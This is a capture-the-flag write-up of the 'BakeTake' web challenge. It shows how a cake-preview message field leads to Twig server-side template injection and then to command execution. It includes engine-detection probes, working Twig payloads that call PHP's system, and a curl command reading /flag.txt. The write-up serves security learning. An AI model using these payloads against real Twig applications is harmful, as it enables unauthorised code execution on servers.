---
title: "BakeTake"
summary: "The message field of the cake preview is injected into the source of a Twig (PHP) template: SSTI, then RCE through a Twig filter that accepts a PHP callable."
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters). Individual write-up, played under the handle **r0r0**. Flags are redacted on purpose (`WEBVERSE{REDACTED}`).*

## Briefing

> BakeTake is a French patisserie that pipes a message of your choosing across a celebration cake. Design a cake, type the message, and the site shows a live preview of exactly how it will read. **Take a close look at how it builds that "Your cake will say..." preview.**

The hint points at **how the preview is built**: a user message reflected into a server-side render = **Server-Side Template Injection (SSTI)**.

## Recon

- **PHP** backend (`index.php`, `order.php`, `preview.php`).
- `/order.php`: a form that does `POST /preview.php` with the fields `cake`, `size`, `flavor`, `occasion`, **`message`**.
- The response renders `Your cake will say: <message>`, an SSTI candidate.

### Engine detection

```
message=HELLO       -> Your cake will say: HELLO
message={{7*7}}     -> Your cake will say: 49        # SSTI
message={{7*"7"}}   -> Your cake will say: 49        # Twig (Jinja2 would give 7777777)
message=${7*7}      -> ${7*7}       (not evaluated)
```

`{{7*7}}` is evaluated, and `7*"7" == 49` (numeric coercion): the engine is **Twig** (PHP).

## Exploitation

Twig exposes the `filter` / `map` filters, which accept a **PHP callable**, so we pass `system`:

```twig
{{ ["id"] | filter("system") | join }}
```

Response:

```
Your cake will say: uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE confirmed as `www-data`. Reading the flag:

```twig
{{ ["cat /flag.txt"] | filter("system") | join }}
```

```
Your cake will say: WEBVERSE{REDACTED}
```

Typical curl request:

```bash
curl -sk https://<host>/preview.php \
  --data 'cake=1&size=1&flavor=1&occasion=1' \
  --data-urlencode 'message={{["cat /flag.txt"]|filter("system")|join}}'
```

Other useful Twig payloads:

```twig
{{ ["id"]|map("system")|join }}             # map -> callable
{{ ["id",0]|reduce((c,x)=>system(x)) }}     # reduce
```

## Recap

**Chain:** `message` field of `/preview.php` → injected into the source of a **Twig (PHP) template** → **SSTI** → `{{ ["cmd"]|filter("system")|join }}` runs a PHP callable → **RCE** as `www-data` → `cat /flag.txt`.
